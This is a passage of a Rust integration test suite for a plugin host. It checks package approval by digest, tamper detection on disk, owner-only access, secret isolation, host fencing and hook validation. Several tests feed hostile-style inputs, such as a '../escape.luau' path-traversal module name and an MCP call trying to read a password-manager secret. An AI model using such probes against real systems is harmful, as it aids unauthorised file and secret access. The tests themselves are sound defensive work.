            "manifest": { "id": "broken", "name": "Broken", "version": "1", "apiVersion": 2, "capabilities": [] },
            "source": "return function() end",
        }),
    ] {
        assert!(common::package_install(&s, &invalid).await.is_err());
    }
    let package = pinger("1.0.0", &["timers", "storage", "http"]);
    common::package_install(&s, &package).await.unwrap();
    let pinger_entry = async || {
        let catalog = common::package_catalog(&s).await.unwrap();
        catalog["packages"]
            .as_array()
            .unwrap()
            .iter()
            .find(|item| item["id"] == "pinger")
            .unwrap()
            .clone()
    };
    let entry = pinger_entry().await;
    assert_eq!(entry["status"], "needs_approval");
    let input = json!({
        "name": "Core status",
        "settings": { "team": "configured-team" },
        "token": "secret-key",
        "enabled": true,
    });
    assert_eq!(
        common::save_plugin(&s, "pinger", &input, None)
            .await
            .unwrap_err()
            .status,
        403
    );

    let source_path = root.path().join("data/plugins/pinger/1.0.0/main.luau");
    let original_source = text(&package, "source");
    std::fs::write(
        &source_path,
        format!("{original_source}\n-- changed after review"),
    )
    .unwrap();
    assert_eq!(
        common::package_approve(&s, "pinger", "1.0.0", text(&entry["versions"][0], "digest"))
            .await
            .unwrap_err()
            .status,
        409
    );
    assert!(registry::active(&s, "pinger").await.is_err());
    std::fs::write(&source_path, original_source).unwrap();
    common::package_approve(&s, "pinger", "1.0.0", text(&entry["versions"][0], "digest"))
        .await
        .unwrap();
    for bad in [json!({ "team": "core", "other": 1 }), json!({})] {
        let mut input = input.clone();
        input["settings"] = bad;
        assert!(
            common::save_plugin(&s, "pinger", &input, None)
                .await
                .is_err()
        );
    }
    let connection: Connection = serde_json::from_value(
        common::save_plugin(&s, "pinger", &input, None)
            .await
            .unwrap(),
    )
    .unwrap();
    assert!(
        connection.agent_id.is_empty(),
        "plugins without conversations get no agent"
    );

    let mut session = session(&s, "pinger").await;
    runtime::begin(&s, &connection, &mut session).await.unwrap();
    let mut timer = common::plugin_timers(&s.store).await.unwrap().remove(0);
    assert!(timer["at"].as_i64().unwrap() > now() + 50_000);
    timer["at"] = json!(now());
    common::put_plugin_timer(&s.store, timer).await.unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let requests = mock.requests.lock().await;
    assert_eq!(requests.len(), 2, "the undeclared host was never contacted");
    assert_eq!(requests[0].path, "/v1/ping");
    assert_eq!(requests[0].headers["x-api-key"], "secret-key");
    assert_eq!(requests[0].body, json!({ "team": "configured-team" }));
    assert!(requests[1].headers.get("x-api-key").is_none());
    drop(requests);
    let instance_id = connection.id.clone();
    let stored = s
        .store
        .read(move |db| {
            let keys = db.plugin_storage_keys(&instance_id)?;
            keys.into_iter()
                .map(|key| {
                    Ok(json!({ "key": key, "value": db.plugin_storage(&instance_id,&key)? }))
                })
                .collect::<cairn_installation::error::Result<Vec<_>>>()
        })
        .await
        .unwrap();
    let value = |key: &str| stored.iter().find(|item| item["key"] == key).unwrap()["value"].clone();
    assert_eq!(value("status"), 200);
    assert!(value("blocked").as_str().unwrap().contains("forbidden"));
    assert_eq!(
        value("redirect"),
        302,
        "redirects are returned, never followed"
    );
    session.stop().await;

    // Editing an approved package on disk withdraws it until it is approved again.
    let source = root.path().join("data/plugins/pinger/1.0.0/main.luau");
    let original = std::fs::read_to_string(&source).unwrap();
    let has_pinger = |packages: &[registry::Package]| {
        packages
            .iter()
            .any(|package| package.manifest.id == "pinger")
    };
    assert!(has_pinger(&registry::all_active(&s).await.unwrap()));
    std::fs::write(&source, "return { start = function() end }").unwrap();
    assert!(!has_pinger(&registry::all_active(&s).await.unwrap()));
    assert_eq!(
        registry::active(&s, "pinger").await.err().unwrap().status,
        403
    );
    std::fs::write(&source, &original).unwrap();
    assert!(has_pinger(&registry::all_active(&s).await.unwrap()));
    assert!(registry::active(&s, "pinger").await.is_ok());

    // A new version waits for approval; the owner can roll back afterwards.
    common::package_install(
        &s,
        &pinger(
            "1.1.0",
            &["timers", "storage", "http", "conversations.submit"],
        ),
    )
    .await
    .unwrap();
    let entry = pinger_entry().await;
    assert_eq!(entry["status"], "update");
    assert_eq!(entry["active"], "1.0.0");
    assert!(registry::activate(&s, "pinger", "1.1.0").await.is_err());
    common::package_approve(
        &s,
        "pinger",
        "1.1.0",
        text(
            entry["versions"]
                .as_array()
                .unwrap()
                .iter()
                .find(|v| v["version"] == "1.1.0")
                .unwrap(),
            "digest",
        ),
    )
    .await
    .unwrap();
    assert_eq!(
        registry::active(&s, "pinger")
            .await
            .unwrap()
            .manifest
            .version,
        "1.1.0"
    );
    registry::activate(&s, "pinger", "1.0.0").await.unwrap();
    assert_eq!(
        registry::active(&s, "pinger")
            .await
            .unwrap()
            .manifest
            .version,
        "1.0.0"
    );

    assert_eq!(
        registry::uninstall(&s, "pinger").await.unwrap_err().status,
        409
    );
    connections::remove(&s, "pinger", &connection.id)
        .await
        .unwrap();
    registry::uninstall(&s, "pinger").await.unwrap();
    assert!(!root.path().join("data/plugins/pinger").exists());
    assert!(registry::uninstall(&s, "discord").await.is_err());
    server.abort();
}

#[tokio::test]
async fn plugin_management_is_owner_only_and_mcp_never_returns_secret_reads() {
    let (_root, s, _connection) = fixture().await;
    let app = cairn_installation::http::router(s.clone()).await.unwrap();
    let response = common::send(
        &app,
        common::request("GET", "/api/plugins")
            .extension(cairn_installation::auth::InstallationIdentity::trusted(
                cairn_installation::auth::InstallationRole::Member,
                "member",
            ))
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(response.status(), StatusCode::FORBIDDEN);
    let token = common::bearer_for_agent(&s, MAIN_AGENT_ID, "Inspect").await;
    let response = common::send(
        &app,
        common::request("POST", "/mcp-workspace")
            .header("authorization", format!("Bearer {token}"))
            .body(Body::from(
                json!({
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "tools/call",
                    "params": { "name": "onepassword", "arguments": { "operation": "read" } }
                })
                .to_string(),
            ))
            .unwrap(),
    )
    .await;
    let response = common::read_json(response).await;
    assert!(
        response["result"]["isError"] == true || response["error"].is_object(),
        "{response}"
    );
    assert!(response["result"]["structuredContent"].is_null());
    let response = common::send(
        &app,
        common::request("POST", "/plugin-command")
            .header("authorization", "Bearer invalid")
            .body(Body::from(
                json!({ "plugin": "onepassword", "arguments": { "operation": "read" } })
                    .to_string(),
            ))
            .unwrap(),
    )
    .await;
    assert_eq!(response.status(), StatusCode::UNAUTHORIZED);
    let catalog = s.store.instances_fixture().await.unwrap();
    assert!(
        !serde_json::to_string(&catalog)
            .unwrap()
            .contains("synthetic_discord_token")
    );
}

#[tokio::test]
async fn installed_packages_can_be_split_into_modules_and_any_file_change_needs_review() {
    let (root, s, _) = service().await;
    let package = |modules: Value| {
        json!({
            "manifest": {
                "id": "splitter", "name": "Splitter", "version": "1.0.0", "apiVersion": 2,
                "capabilities": [],
            },
            "source": "local greet = require('./lib/greet')\nreturn { probe = function(event) return greet.hello(event.name) end }",
            "modules": modules,
        })
    };
    for invalid in [
        json!({ "../escape.luau": "return {}" }),
        json!({ "lib/Greet.luau": "return {}" }),
        json!({ "lib/greet.luau": 42 }),
        json!({ "lib/other.luau": "return {}" }),
        json!({ "lib/greet.luau": "return require('./missing')" }),
    ] {
        assert!(
            common::package_install(&s, &package(invalid.clone()))
                .await
                .is_err(),
            "{invalid}"
        );
    }
    let modules = json!({
        "lib/greet.luau": "local text = require('./text')\nreturn { hello = function(name) return text.upper('hello ') .. name end }",
        "lib/text.luau": "return { upper = string.upper }",
    });
    let installed = common::package_install(&s, &package(modules))
        .await
        .unwrap();
    assert_eq!(
        installed["files"],
        json!([
            { "path": "main.luau", "bytes": 106 },
            { "path": "lib/greet.luau", "bytes": 104 },
            { "path": "lib/text.luau", "bytes": 31 },
        ])
    );
    let directory = root.path().join("data/plugins/splitter/1.0.0");
    assert!(directory.join("lib/greet.luau").is_file());
    common::package_approve(&s, "splitter", "1.0.0", text(&installed, "digest"))
        .await
        .unwrap();
    let active = registry::active(&s, "splitter").await.unwrap();
    assert_eq!(active.source.modules.len(), 2);
    let result = s
        .plugins
        .host
        .invoke(
            &worker(),
            &active.manifest,
            &active.source,
            "probe",
            json!({ "name": "Ada" }),
            |_, _| async { Err(Denied("forbidden")) },
        )
        .await
        .unwrap();
    assert_eq!(result, "HELLO Ada");

    let connection = common::save_plugin(
        &s,
        "splitter",
        &json!({
            "name": "Module instance", "enabled": true,
        }),
        None,
    )
    .await
    .unwrap();

    // Editing a module, adding one or linking one withdraws the approval.
    let original = std::fs::read_to_string(directory.join("lib/text.luau")).unwrap();
    std::fs::write(
        directory.join("lib/text.luau"),
        "return { upper = string.lower }",
    )
    .unwrap();
    assert_eq!(
        registry::active(&s, "splitter").await.err().unwrap().status,
        403
    );
    let paused = common::enable_plugin(
        &s,
        "splitter",
        text(&connection, "id"),
        &json!({ "enabled": false }),
    )
    .await
    .unwrap();
    assert_eq!(paused["enabled"], false);
    assert!(
        !connections::get(&s, "splitter", text(&connection, "id"))
            .await
            .unwrap()
            .enabled
    );
    std::fs::write(directory.join("lib/text.luau"), &original).unwrap();
    registry::active(&s, "splitter").await.unwrap();
    std::fs::write(directory.join("extra.luau"), "return {}").unwrap();
    assert_eq!(
        registry::active(&s, "splitter").await.err().unwrap().status,
        403
    );
    std::fs::remove_file(directory.join("extra.luau")).unwrap();
    std::os::unix::fs::symlink(directory.join("main.luau"), directory.join("link.luau")).unwrap();
    assert!(registry::active(&s, "splitter").await.is_err());
    std::fs::remove_file(directory.join("link.luau")).unwrap();
    registry::active(&s, "splitter").await.unwrap();
}

#[tokio::test]
async fn deleting_a_shared_source_during_setup_does_not_commit_its_draft_or_secrets() {
    let (_root, s, _agent) = service().await;
    let (started, release, server) = common::plugin_check_barrier(&s).await;
    let installed = common::package_install(&s,&json!({
        "manifest": {
            "id": "shared-fenced", "name": "Shared fenced", "version": "1", "apiVersion": 2,
            "capabilities": ["http"], "hosts": ["api.example.test"], "instanceForm": true,
            "settings": [
                { "key": "clientId", "title": "Client ID", "type": "string", "required": true },
                { "key": "clientSecret", "title": "Client secret", "type": "secret", "required": true },
                { "key": "check", "title": "Check", "type": "boolean", "default": false }
            ],
            "setup": { "steps": [
                { "id": "app", "kind": "settings", "title": "App", "shared": true, "settings": ["clientId","clientSecret"] },
                { "id": "instance", "kind": "settings", "title": "Instance", "settings": ["check"] }
            ] }
        },
        "source": "return { form = function(input) if input.values.check then cairn.http.request({ url = 'https://api.example.test/check' }) end return {} end }"
    })).await.unwrap();
    common::package_approve(&s, "shared-fenced", "1", text(&installed, "digest"))
        .await
        .unwrap();
    let source = common::save_plugin(
        &s,
        "shared-fenced",
        &json!({
            "name": "Source",
            "enabled": false,
            "settings": { "clientId": "app" },
            "secrets": { "clientSecret": "synthetic-secret" },
        }),
        None,
    )
    .await
    .unwrap();
    let source_id = text(&source, "id");
    let input = json!({ "name": "Stale draft", "enabled": false, "settings": { "check": true }, "sharedFrom": source_id });
    let remove = async {
        started.notified().await;
        connections::remove(&s, "shared-fenced", source_id)
            .await
            .unwrap();
        release.notify_one();
    };
    let (result, ()) = tokio::time::timeout(Duration::from_secs(15), async {
        tokio::join!(
            common::save_plugin(&s, "shared-fenced", &input, None),
            remove
        )
    })
    .await
    .unwrap();
    assert!(result.is_err());
    assert!(s.store.plugin_instances().await.unwrap().is_empty());
    assert!(
        s.vault
            .get(&connections::secrets_key(source_id))
            .await
            .unwrap()
            .is_none()
    );
    server.abort();
}

async fn hooks_fixture() -> (TempDir, Arc<Service>, Connection, registry::Package) {
    let (root, s, _agent) = service().await;
    let installed = common::package_install(&s, &json!({
        "manifest": {
            "id": "hook-probe", "name": "Hooks", "version": "1", "apiVersion": 2,
            "capabilities": ["hooks", "timers"], "agentAccess": {},
            "resources": [
                { "name": "server", "description": "Server" },
                { "name": "channel", "description": "Channel", "parentType": "server" }
            ],
            "hooks": [{ "name": "message", "description": "Message", "payloadSchema": {
                "type": "object", "required": ["channel"], "additionalProperties": false,
                "properties": { "channel": { "type": "string" } }
            }, "resourceFields": [{ "path": "/channel", "resourceType": "channel" }] }]
        },
        "source": r#"
return {
    socket = function(input) return cairn.hooks.emit(input) end,
    timer = function(input) return cairn.hooks.emit(input.payload) end,
    resources = function(input)
        if input.op == "list" then
            if input.query == "invalid" then return { items = cairn.array({ { resourceType = input.resourceType, id = "x", name = "X" } }) } end
            if input.query == "bad-page" then return { items = cairn.array({}), nextPage = input.page } end
            return { items = cairn.array({ { resourceType = "channel", id = "c", name = input.query, parent = { resourceType = "server", id = "s" } } }), nextPage = input.page + 1 }
        end
        if input.id == "wrong" then return { resourceType = input.resourceType, id = "different", name = "Wrong" } end
        if input.id == "missing-parent" then return { resourceType = "channel", id = input.id, name = "Lost" } end
        if input.id == "unknown-parent" then return { resourceType = "channel", id = input.id, name = "Lost", parent = { resourceType = "server", id = "wrong" } } end
        return { resourceType = input.resourceType, id = input.id, name = input.id,
            parent = if input.resourceType == "channel" then { resourceType = "server", id = "s" } else nil }
    end,
}
"#
    })).await.unwrap();
    common::package_approve(&s, "hook-probe", "1", text(&installed, "digest"))
        .await
        .unwrap();
    let saved = common::save_plugin(
        &s,
        "hook-probe",
        &json!({"name":"Hook instance", "enabled":true}),
        None,
    )
    .await
    .unwrap();
    let connection = connections::get(&s, "hook-probe", text(&saved, "id"))
        .await
        .unwrap();
    common::listen(&s.store, &connection.id, "message").await;
    let package = registry::active(&s, "hook-probe").await.unwrap();
    (root, s, connection, package)
}

#[tokio::test]
async fn hooks_without_a_listening_rule_are_not_recorded() {
    let (_root, s, connection, package) = hooks_fixture().await;
    let rule = connection.id.clone();
    s.store
        .transaction(move |db| {
            db.0.execute("DELETE FROM hook_rule_uses WHERE instance_id=?1", [&rule])?;
            Ok(())
        })
        .await
        .unwrap();
    let mut session = package_session(&s, &package).await;
    let (link, _commands) = socket::Link::channel();
    let emission = json!({ "name": "message", "id": "unheard", "payload": { "channel": "c" } });
    assert_eq!(
        socket::deliver(&s, &connection, &mut session, &link, emission.clone())
            .await
            .unwrap(),
        false
    );
    // It is only kept aside, so a rule on this hook can be tried before it exists.
    cairn_installation::plugins::runtime::tidy_hooks(&s)
        .await
        .unwrap();
    let kept: (i64, String) = s
        .store
        .read(|db| {
            assert_eq!(
                db.0.query_row("SELECT count(*) FROM plugin_hook_events", [], |row| row
                    .get::<_, i64>(0))?,
                0
            );
            Ok(db.0.query_row(
                "SELECT count(*),external_id FROM plugin_hook_samples",
                [],
                |row| Ok((row.get(0)?, row.get(1)?)),
            )?)
        })
        .await
        .unwrap();
    assert_eq!(kept, (1, "unheard".to_owned()));
    common::listen(&s.store, &connection.id, "message").await;
    // The ID was never recorded, so it is admitted once a rule listens.
    assert_eq!(
        socket::deliver(&s, &connection, &mut session, &link, emission)
            .await
            .unwrap(),
        true
    );
    session.stop().await;
}

#[tokio::test]
async fn declared_hooks_emit_from_transport_and_timers_but_not_one_shot_handlers() {
    let (_root, s, connection, package) = hooks_fixture().await;
    let mut session = package_session(&s, &package).await;
    let (link, _commands) = socket::Link::channel();
    let emission = json!({ "name": "message", "id": "transport", "payload": { "channel": "c" } });
    assert_eq!(
        socket::deliver(&s, &connection, &mut session, &link, emission.clone())
            .await
            .unwrap(),
        true
    );
    assert_eq!(
        socket::deliver(&s, &connection, &mut session, &link, emission.clone())
            .await
            .unwrap(),
        false
    );
    for invalid in [
        json!({ "name": "unknown", "id": "x", "payload": { "channel": "c" } }),
        json!({ "name": "message", "id": "x", "payload": { "channel": 1 } }),
        json!({ "name": "message", "id": "x", "payload": {} }),
        json!({ "name": "message", "id": "bad\n", "payload": { "channel": "c" } }),
        json!({ "name": "message", "id": "x", "payload": { "channel": "x".repeat(262_144) } }),
    ] {
        assert!(
            socket::deliver(&s, &connection, &mut session, &link, invalid)
                .await
                .is_err()
        );
    }
    let expected = connection.clone();
    s.store
        .transaction(move |db| {
            db.save_plugin_timer(&cairn_installation::plugins::state::Timer {
                id: cairn_installation::config::id(),
                instance_id: expected.id.clone(),
                revision: expected.revision.clone(),
                name: "poll".into(),
                payload: json!({"name":"message","id":"timer","payload":{"channel":"c"}}),
                at: now() - 1,
            })
        })
        .await
        .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    // A subsequent pump cannot consume or redispatch hooks.
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let expected = connection.clone();
    let digest = package.digest.clone();
    let events = s
        .store
        .read(move |db| db.plugin_hooks(&expected.id, &expected.revision, &digest, now()))
        .await
        .unwrap();
    assert_eq!(events.len(), 2);
    assert!(events.iter().any(|event| event.external_id == "timer"));
    assert!(
        scope::invoke(
            &s,
            &package,
            "socket",
            emission,
            &scope::Scope::Instance(Box::new(connection.clone()))
        )
        .await
        .is_err()
    );
    let context = capabilities::Context {
        management: None,
        connection: connection.clone(),
        manifest: package.manifest.clone(),
        package_digest: None,
        event: json!({"name":"message"}),
        link: None,
        draft: None,
    };
    assert!(
        capabilities::checked(
            &s,
            &context,
            "hooks.emit",
            json!({"name":"message","id":"ordinary","payload":{"channel":"c"}})
        )
        .await
        .is_err()
    );
    common::enable_plugin(&s, "hook-probe", &connection.id, &json!({"enabled":false}))
        .await
        .unwrap();
    assert!(
        socket::deliver(
            &s,
            &connection,
            &mut session,
            &link,
            json!({"name":"message","id":"revoked","payload":{"channel":"c"}})
        )
        .await
        .is_err()
    );
    session.stop().await;
}

#[tokio::test]
async fn resource_listing_and_ancestry_reject_malformed_results_and_cross_instance_access() {
    use cairn_installation::plugins::resources;
    let (_root, s, connection, _package) = hooks_fixture().await;
    let list = |query: &str| {
        serde_json::from_value(json!({
        "pluginId":"hook-probe", "instanceId":connection.id, "resourceType":"channel", "page":2, "query":query,
    })).unwrap()
    };
    let page = resources::list(&s, list("Support"), None).await.unwrap();
    assert_eq!(page.items[0].name, "Support");
    assert_eq!(page.next_page, Some(3));
    for query in ["invalid", "bad-page"] {
        assert!(resources::list(&s, list(query), None).await.is_err());
    }
    assert!(
        resources::list(&s, list("Support"), Some(MAIN_AGENT_ID))
            .await
            .is_err()
    );
    let resolve = |id: &str| {
        serde_json::from_value(json!({
            "pluginId":"hook-probe", "instanceId":connection.id, "resourceType":"channel", "id":id,
        }))
        .unwrap()
    };
    let resolved = resources::resolve(&s, resolve("c"), None).await.unwrap();
    assert_eq!(resolved.resource.id, "c");
    assert_eq!(resolved.ancestors.len(), 1);
    assert_eq!(resolved.ancestors[0].id, "s");
    for id in ["wrong", "missing-parent", "unknown-parent"] {
        assert!(
            resources::resolve(&s, resolve(id), None).await.is_err(),
            "{id}"
        );
    }
    let other = common::save_plugin(
        &s,
        "hook-probe",
        &json!({"name":"Other", "enabled":true}),
        None,
    )
    .await
    .unwrap();
    let cross = serde_json::from_value(json!({
        "pluginId": "discord",
        "instanceId": other["id"],
        "resourceType": "channel",
        "id": "c",
    }))
    .unwrap();
    let error = resources::resolve(&s, cross, None).await.unwrap_err();
    assert_eq!(error.status, 404);
    assert_eq!(error.message, "Plugin connection not found.");
}

#[tokio::test]
async fn hook_registry_compiles_schemas_and_binds_new_declarations_to_approval() {
    let (_root, s, _connection, package) = hooks_fixture().await;
    let mut manifest = package.manifest.clone();
    manifest.version = "2".into();
    let reviewed = package.source.digest(&manifest).unwrap();

    // Only the hook description changed since review.
    let mut changed = manifest.clone();
    changed.hooks[0].description = "Changed".into();
    let altered = common::package_install(
        &s,
        &json!({ "manifest": changed, "source": package.source.main }),
    )
    .await
    .unwrap();
    assert_eq!(altered["digest"], package.source.digest(&changed).unwrap());
    assert_ne!(altered["digest"], reviewed);
    assert_eq!(
        common::package_approve(&s, "hook-probe", &changed.version, &reviewed)
            .await
            .unwrap_err()
            .status,
        409
    );

    let mut manifest = serde_json::to_value(manifest).unwrap();
    manifest["version"] = "4".into();
    manifest["hooks"][0]["payloadSchema"]["properties"]["channel"]["minLength"] = "invalid".into();
    assert!(
        common::package_install(
            &s,
            &json!({"manifest":manifest,"source":package.source.main})
        )
        .await
        .is_err()
    );
}

#[tokio::test]
async fn reapproving_changed_code_fences_loaded_workers_and_invalidates_old_hooks() {
    let (root, s, connection, package) = hooks_fixture().await;
    let mut session = package_session(&s, &package).await;
    let (link, _commands) = socket::Link::channel();
    let emission = json!({"name":"message","id":"first","payload":{"channel":"c"}});
    assert_eq!(
        socket::deliver(&s, &connection, &mut session, &link, emission)
            .await
            .unwrap(),
        true
    );
    let mut source = package.source.clone();
    source
        .main
        .push_str("\n-- Reapproved code with the same manifest\n");
    std::fs::write(
        root.path().join("data/plugins/hook-probe/1/main.luau"),
        &source.main,
    )
    .unwrap();
    let digest = source.digest(&package.manifest).unwrap();
    common::package_approve(&s, "hook-probe", "1", &digest)
        .await
        .unwrap();
    let old = connection.clone();
    let old_digest = package.digest.clone();
    assert!(
        s.store
            .read(move |db| db.plugin_hooks(&old.id, &old.revision, &old_digest, now()))
            .await
            .unwrap()
            .is_empty()
    );
    assert!(
        socket::deliver(
            &s,
            &connection,
            &mut session,
            &link,
            json!({"name":"message","id":"stale","payload":{"channel":"c"}})
        )
        .await
        .is_err()
    );
    session.stop().await;
}
